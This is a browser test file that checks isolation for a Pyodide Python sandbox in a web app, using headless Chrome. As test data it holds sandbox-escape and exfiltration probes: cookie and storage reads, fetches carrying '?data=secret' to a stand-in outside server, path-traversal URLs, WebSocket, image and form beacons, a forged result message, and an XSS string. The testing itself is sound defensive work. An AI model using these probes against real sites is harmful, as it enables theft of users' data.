// The Python sandbox in a real Chrome against a production build: `npm run build:check && npm run test:browser`.
// Pyodide comes from its public CDN. Chrome can reach nothing else: every other name is made unknown to it.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { spawn, type ChildProcess } from "node:child_process";
import { once } from "node:events";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { build } from "esbuild";

const CHROME = process.env.CHROME_PATH ?? (process.platform === "darwin" ? "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" : "google-chrome");
const APP = "http://127.0.0.1:3217";
const CDN = "https://cdn.jsdelivr.net";
const folder = mkdtempSync(join(tmpdir(), "luno-browser-"));
const hits: string[] = []; // requests that reached the other site
let app: ChildProcess, chrome: ChildProcess, other: Server, otherSite: string, socket: WebSocket, session: string;
let nextId = 0;
const waiting = new Map<number, (reply: any) => void>();

function call(method: string, params: object = {}, sessionId?: string): Promise<any> {
  const id = ++nextId;
  socket.send(JSON.stringify({ id, method, params, sessionId }));
  return new Promise((resolve, reject) => waiting.set(id, (reply) => (reply.error ? reject(new Error(reply.error.message)) : resolve(reply.result))));
}
/** Runs JavaScript in the app's page and gives its result. */
async function page(expression: string) {
  const { result, exceptionDetails } = await call("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true }, session);
  if (exceptionDetails) throw new Error(exceptionDetails.exception?.description ?? exceptionDetails.text);
  return result.value;
}
const python = (code: string) => page(`python.runPython(${JSON.stringify(code)}).then((r) => ({ ...r, images: r.images.map((i) => [...i.slice(0, 8), i.length]) }))`);
/** The JSON a Python program prints in its last line. */
async function report(code: string) {
  const { stdout, error } = await python(code);
  assert.equal(error, undefined);
  return JSON.parse(stdout.trim().split("\n").at(-1));
}
/** Python that tries each JavaScript expression in a fresh worker, where a hostile program can run any script. */
const tryAll = (attempts: Record<string, string>) => `
import js, json
from pyodide.ffi import to_js, create_once_callable
source = ${JSON.stringify(`
const attempts = {${Object.entries(attempts).map(([name, code]) => `${JSON.stringify(name)}: async () => (${code})`).join(",")}};
(async () => {
  const results = {};
  for (const [name, run] of Object.entries(attempts)) {
    try { results[name] = "WORKED: " + String(await run()).slice(0, 80); } catch (e) { results[name] = "stopped: " + e.name + " " + e.message; }
  }
  postMessage(JSON.stringify(results));
})()`)}
url = js.URL.createObjectURL(js.Blob.new(to_js([source])))
done = js.Promise.withResolvers()
worker = js.Worker.new(url)
worker.onmessage = create_once_callable(lambda event: done.resolve(event.data))
print(await done.promise)
`;

before(async () => {
  other = createServer((req, res) => {
    hits.push(req.url!);
    res.setHeader("Access-Control-Allow-Origin", "*").end("other site");
  }).listen(0, "127.0.0.1");
  await once(other, "listening");
  otherSite = `http://127.0.0.1:${(other.address() as AddressInfo).port}`;

  app = spawn("node_modules/.bin/next", ["start", "-p", "3217", "-H", "127.0.0.1"], { env: { ...process.env, NEXT_DIST_DIR: ".next-check" }, stdio: "ignore" });
  for (let i = 0; !(await fetch(`${APP}/python-sandbox.html`).then((r) => r.ok, () => false)); i++) {
    assert.ok(i < 100, "the app did not start");
    await new Promise((r) => setTimeout(r, 200));
  }

  chrome = spawn(CHROME, ["--headless=new", "--enable-logging=stderr", "--remote-debugging-port=0", `--user-data-dir=${folder}`, "--no-first-run", "--disable-background-networking", `--log-net-log=${folder}/net.json`,
    "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE cdn.jsdelivr.net, EXCLUDE 127.0.0.1", "about:blank"], { stdio: ["ignore", "ignore", "pipe"] });
  const address = await new Promise<string>((resolve) => {
    let text = "";
    chrome.stderr!.on("data", (chunk) => {
      if (/CONSOLE/.test(chunk)) console.info(String(chunk).slice(0, 1000));
      const found = /ws:\/\/\S+/.exec((text += chunk));
      if (found) resolve(found[0]);
    });
  });
  socket = new WebSocket(address);
  await once(socket, "open");
  socket.addEventListener("message", ({ data }) => {
    const reply = JSON.parse(data);
    waiting.get(reply.id)?.(reply);
    waiting.delete(reply.id);
  });
  // A page of the app itself, so its headers count. This one does not go through Clerk.
  const { targetId } = await call("Target.createTarget", { url: `${APP}/nothing.html` });
  ({ sessionId: session } = await call("Target.attachToTarget", { targetId, flatten: true }));
  while ((await page("document.readyState + location.origin")) !== "complete" + APP) await new Promise((r) => setTimeout(r, 100));
  const { outputFiles } = await build({ entryPoints: ["src/lib/python/runPython.ts"], bundle: true, format: "iife", globalName: "python", write: false });
  await page(`${outputFiles[0].text}; window.python = python; document.cookie = "secret=1"; localStorage.secret = "1"; null`);
});
after(async () => {
  socket?.close();
  other?.close();
  for (const child of [app, chrome]) if (child?.exitCode === null && child.kill()) await once(child, "exit");
  rmSync(folder, { recursive: true, force: true, maxRetries: 5 });
});

test("code runs, prints, reports its mistakes and draws charts", async () => {
  const good = await python("import sys\nprint('<img src=x onerror=alert(1)>')\nprint('warn', file=sys.stderr)");
  assert.deepEqual({ ...good, seconds: 0 }, { ok: true, stdout: "<img src=x onerror=alert(1)>\n", stderr: "warn\n", images: [], seconds: 0 });

  const bad = await python("print('before')\n1 / 0");
  assert.equal(bad.ok, false);
  assert.equal(bad.stdout, "before\n");
  assert.match(bad.error, /^ {2}File "<exec>", line 2[\s\S]*ZeroDivisionError: division by zero\s*$/);
  assert.equal((await python("import sys\nsys.exit(0)")).ok, true);
  assert.equal((await python("input()")).ok, false);

  const chart = await python("import numpy as np\nimport matplotlib.pyplot as plt\nplt.plot(np.arange(5))\nplt.show()");
  assert.equal(chart.error, undefined);
  assert.equal(chart.stderr, "");
  assert.equal(chart.images.length, 1);
  assert.deepEqual(chart.images[0].slice(0, 8), [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
});

test("the code has no cookies, storage, page or window", async () => {
  const results = await report(tryAll({
    cookies: "document.cookie", cookieStore: "cookieStore.getAll()", localStorage: "localStorage.secret", indexedDB: "indexedDB.open('x')", caches: "caches.open('x')", files: "navigator.storage.getDirectory()",
    parent: "parent.document", top: "top.location", opener: "opener.location", window: "window.open('/')",
  }));
  console.info("page", results);
  for (const [name, result] of Object.entries(results)) assert.match(result as string, /^stopped/, name);
  assert.equal(Object.keys(results).length, 10);
});

test("the code can fetch the Pyodide folder and nothing else", async () => {
  const before = hits.length;
  const results = await report(tryAll({
    folder: `fetch("${CDN}/pyodide/v314.0.8/full/pyodide-lock.json?data=secret").then((r) => r.status)`,
    api: `fetch("${APP}/api/chat", { credentials: "include" }).then((r) => r.status)`,
    other: `fetch("${otherSite}/?data=secret", { mode: "no-cors" }).then((r) => r.type)`,
    cdn: `fetch("${CDN}/npm/jquery@3.7.1/package.json?data=secret").then((r) => r.status)`,
    climb: `fetch("${CDN}/pyodide/v314.0.8/full/../../../npm/jquery@3.7.1/package.json").then((r) => r.status)`,
    encoded: `fetch("${CDN}/pyodide/v314.0.8/full/..%2F..%2F..%2Fnpm%2Fjquery@3.7.1%2Fpackage.json").then((r) => { if (!r.ok) throw new Error(r.status); return r.status })`,
    script: `import("${otherSite}/x.js")`,
    socket: `new Promise((ok, no) => { const s = new WebSocket("${otherSite.replace("http", "ws")}/ws"); s.onopen = ok; s.onerror = () => no(new Error()) })`,
    events: `new Promise((ok, no) => { const s = new EventSource("${otherSite}/events"); s.onopen = ok; s.onerror = () => no(new Error()) })`,
  }));
  console.info("network", results);
  // What the policy cannot stop: words in an address inside the allowed folder do reach jsDelivr.
  assert.match(results.folder, /^WORKED: 200/);
  delete results.folder;
  for (const [name, result] of Object.entries(results)) assert.match(result as string, /^stopped/, name);
  assert.equal(hits.length, before);
});

test("the frame around the code cannot reach the app either, also when its page is opened directly", async () => {
  // Runs in the frame's own document, where the code never is.
  const { frameTree } = await call("Page.getFrameTree", {}, session);
  assert.ok(frameTree);
  await page(`window.probe = Object.assign(document.createElement("iframe"), { src: "/python-sandbox.html" }); probe.setAttribute("sandbox", "allow-scripts"); new Promise((r) => { probe.onload = r; document.body.append(probe) }).then(() => null)`);
  const attempts = `(async () => {
    const results = {};
    const attempts = {
      cookies: () => document.cookie, storage: () => localStorage.secret, parent: () => parent.document.title, top: () => { if (top === self) throw new Error(); top.location.href = "${otherSite}/top"; },
      popup: () => { if (!open("${otherSite}/popup")) throw new Error(); }, api: () => fetch("${APP}/api/chat"), image: () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = () => no(new Error()); i.src = "${otherSite}/image"; }),
    };
    for (const [name, run] of Object.entries(attempts)) try { await run(); results[name] = "WORKED"; } catch (e) { results[name] = "stopped"; }
    const form = Object.assign(document.createElement("form"), { action: "${otherSite}/form", method: "post" }); document.body.append(form); form.submit();
    await new Promise((r) => setTimeout(r, 300));
    return { ...results, origin: self.origin };
  })()`;
  const evaluateIn = async (matches: (t: any) => boolean) => {
    const { targetInfos } = await call("Target.getTargets", { filter: [{}] });
    const target = targetInfos.find(matches);
    assert.ok(target, "the frame has a process of its own in this Chrome");
    const { sessionId } = await call("Target.attachToTarget", { targetId: target.targetId, flatten: true });
    return (await call("Runtime.evaluate", { expression: attempts, awaitPromise: true, returnByValue: true, userGesture: false }, sessionId)).result.value;
  };
  const stopped = { cookies: "stopped", storage: "stopped", parent: "stopped", top: "stopped", popup: "stopped", api: "stopped", image: "stopped", origin: "null" };
  assert.deepEqual(await evaluateIn((t) => t.type === "iframe" && t.url.endsWith("/python-sandbox.html")), stopped);
  await page("probe.remove()");

  const { targetId } = await call("Target.createTarget", { url: `${APP}/python-sandbox.html` });
  await new Promise((r) => setTimeout(r, 500));
  assert.deepEqual(await evaluateIn((t) => t.targetId === targetId), { ...stopped, parent: "WORKED" }); // its parent is itself
  await call("Target.closeTarget", { targetId });
  assert.deepEqual(hits, []);
  assert.equal(await page("location.origin"), APP);
});

test("a faked result counts as the code's own result, once, in the right shape and size", async () => {
  await page(`window.seen = []; addEventListener("message", ({ data }) => seen.push(data)); null`);
  const fake = await python(`
import js
from pyodide.ffi import to_js
def d(**k): return to_js(k, dict_converter=js.Object.fromEntries)
js.postMessage(d(type="result", token="guess", ok=True, stdout="x" * 50_000_000, stderr=5, images=[1, "png"], seconds=0, html="<b>"))
js.postMessage(d(ok=True, stdout="second", stderr="", images=[]))
while True: pass`);
  const { seconds, ...rest } = fake;
  assert.deepEqual(rest, { ok: true, stdout: "x".repeat(20_000), stderr: "", images: [] });
  assert.ok(seconds < 15, String(seconds));
  const seen = await page(`seen.filter((m) => m.type === "result").map((m) => [Object.keys(m).sort().join(), JSON.stringify(m).length])`);
  assert.equal(seen.length, 1);
  assert.equal(seen[0][0], "images,ok,stderr,stdout,token,type");
  assert.ok(seen[0][1] < 21_000);
});

test("100 MB of output is cut to size", async () => {
  const { ok, stdout, seconds } = await python("line = 'x' * 999_999\nfor _ in range(100): print(line)");
  console.info("100 MB", seconds);
  assert.equal(ok, true);
  assert.equal(stdout.length, 20_000);
  assert.match(stdout, /\[The rest was cut\]$/);
});

test("an endless loop ends after 20 seconds while the page goes on, another run works beside it, and nothing is left", async () => {
  const [loop, other, longestPause] = await Promise.all([
    python("while True: pass"),
    python("print(2)"),
    page(`new Promise((done) => { let last = performance.now(), longest = 0; const id = setInterval(() => { const now = performance.now(); longest = Math.max(longest, now - last); last = now; }, 50); setTimeout(() => { clearInterval(id); done(longest); }, 15000); })`),
  ]);
  console.info("longest pause of the page, ms", longestPause);
  assert.equal(loop.error, "Stopped: the code ran for more than 20 seconds.");
  assert.ok(loop.seconds >= 20 && loop.seconds < 21, String(loop.seconds));
  assert.equal(other.stdout, "2\n");
  assert.ok(longestPause < 1000, String(longestPause));

  assert.equal(await page(`(async () => { const stop = new AbortController(); const run = python.runPython("while True: pass", { signal: stop.signal, onProgress: (t) => t === "Running" && stop.abort(new Error("cancelled")) }); return run.catch((e) => e.message) })()`), "cancelled");
  // Chrome gives a worker that is busy a few seconds before it ends it by force.
  const removed = Date.now();
  let left: any[];
  do {
    await new Promise((r) => setTimeout(r, 200));
    left = (await call("Target.getTargets", { filter: [{}] })).targetInfos.filter((t: any) => /worker|iframe/.test(t.type));
  } while (left.length && Date.now() - removed < 10_000);
  console.info("last worker gone after, ms", Date.now() - removed);
  assert.deepEqual(left, []);
  assert.equal(await page("document.querySelectorAll('iframe').length"), 0);
});

test("Chrome sent nothing to any other host", async () => {
  await call("Browser.close").catch(() => {});
  if (chrome.exitCode === null) await once(chrome, "exit");
  const urls = new Set([...readFileSync(`${folder}/net.json`, "utf8").matchAll(/"url":"(https?:\/\/[^"]+)"/g)].map(([, url]) => url));
  const cdn = [...urls].filter((url) => url.startsWith(CDN));
  assert.ok(cdn.length > 0);
  console.info("jsDelivr", cdn);
  assert.deepEqual(cdn.filter((url) => !url.startsWith(`${CDN}/pyodide/v314.0.8/full/`)), []);
});
